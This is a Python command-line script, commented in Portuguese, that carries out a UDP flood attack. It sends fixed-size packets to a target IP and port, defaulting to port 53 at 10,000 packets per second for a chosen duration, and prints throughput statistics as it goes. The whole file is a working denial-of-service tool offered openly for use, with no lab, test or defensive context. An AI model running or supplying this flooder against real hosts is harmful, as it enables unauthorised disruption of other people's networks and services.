#!/usr/bin/env python3
import sys
import argparse
import random
import time
import socket
from datetime import datetime

class UdpFloodAttack:
    def __init__(self, target_ip, target_port, duration=10, packets_per_sec=10000, payload_size=512):
        self.target_ip = target_ip
        self.target_port = target_port
        self.duration = duration
        self.pps = packets_per_sec
        self.payload_size = payload_size
        self.packets_sent = 0
    
    def send_udp_flood(self):
        """Envia UDP packets"""
        sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        payload = b'X' * self.payload_size
        
        start_time = time.time()
        last_count_time = start_time
        
        print(f"[UDP FLOOD] Iniciando ataque em {self.target_ip}:{self.target_port}")
        print(f"[UDP FLOOD] Taxa: {self.pps} pps, Payload: {self.payload_size} bytes")
        print(f"[UDP FLOOD] Duração: {self.duration}s")
        
        while (time.time() - start_time) < self.duration:
            try:
                sock.sendto(payload, (self.target_ip, self.target_port))
                self.packets_sent += 1
            except Exception as e:
                print(f"[UDP FLOOD] Erro: {e}")
            
            # Stats
            current_time = time.time()
            if (current_time - last_count_time) >= 1.0:
                elapsed = current_time - start_time
                real_pps = self.packets_sent / elapsed if elapsed > 0 else 0
                throughput_mbps = (self.packets_sent * self.payload_size * 8) / (elapsed * 1e6)
                print(f"[{datetime.now()}] {self.packets_sent} packets ({real_pps:.0f} pps, {throughput_mbps:.2f} Mbps)")
                last_count_time = current_time
            
            # Taxa
            time.sleep(1.0 / self.pps)
        
        sock.close()
        print(f"\n[UDP FLOOD] Finalizado! Total: {self.packets_sent} packets")

if __name__ == '__main__':
    parser = argparse.ArgumentParser(description='UDP Flood Attack')
    parser.add_argument('target_ip', help='IP alvo')
    parser.add_argument('-p', '--port', type=int, default=53, help='Porta alvo')
    parser.add_argument('-d', '--duration', type=int, default=10, help='Duração (s)')
    parser.add_argument('-r', '--rate', type=int, default=10000, help='Taxa (pps)')
    parser.add_argument('-s', '--size', type=int, default=512, help='Tamanho payload')
    
    args = parser.parse_args()
    
    attack = UdpFloodAttack(args.target_ip, args.port, args.duration, args.rate, args.size)
    attack.send_udp_flood()
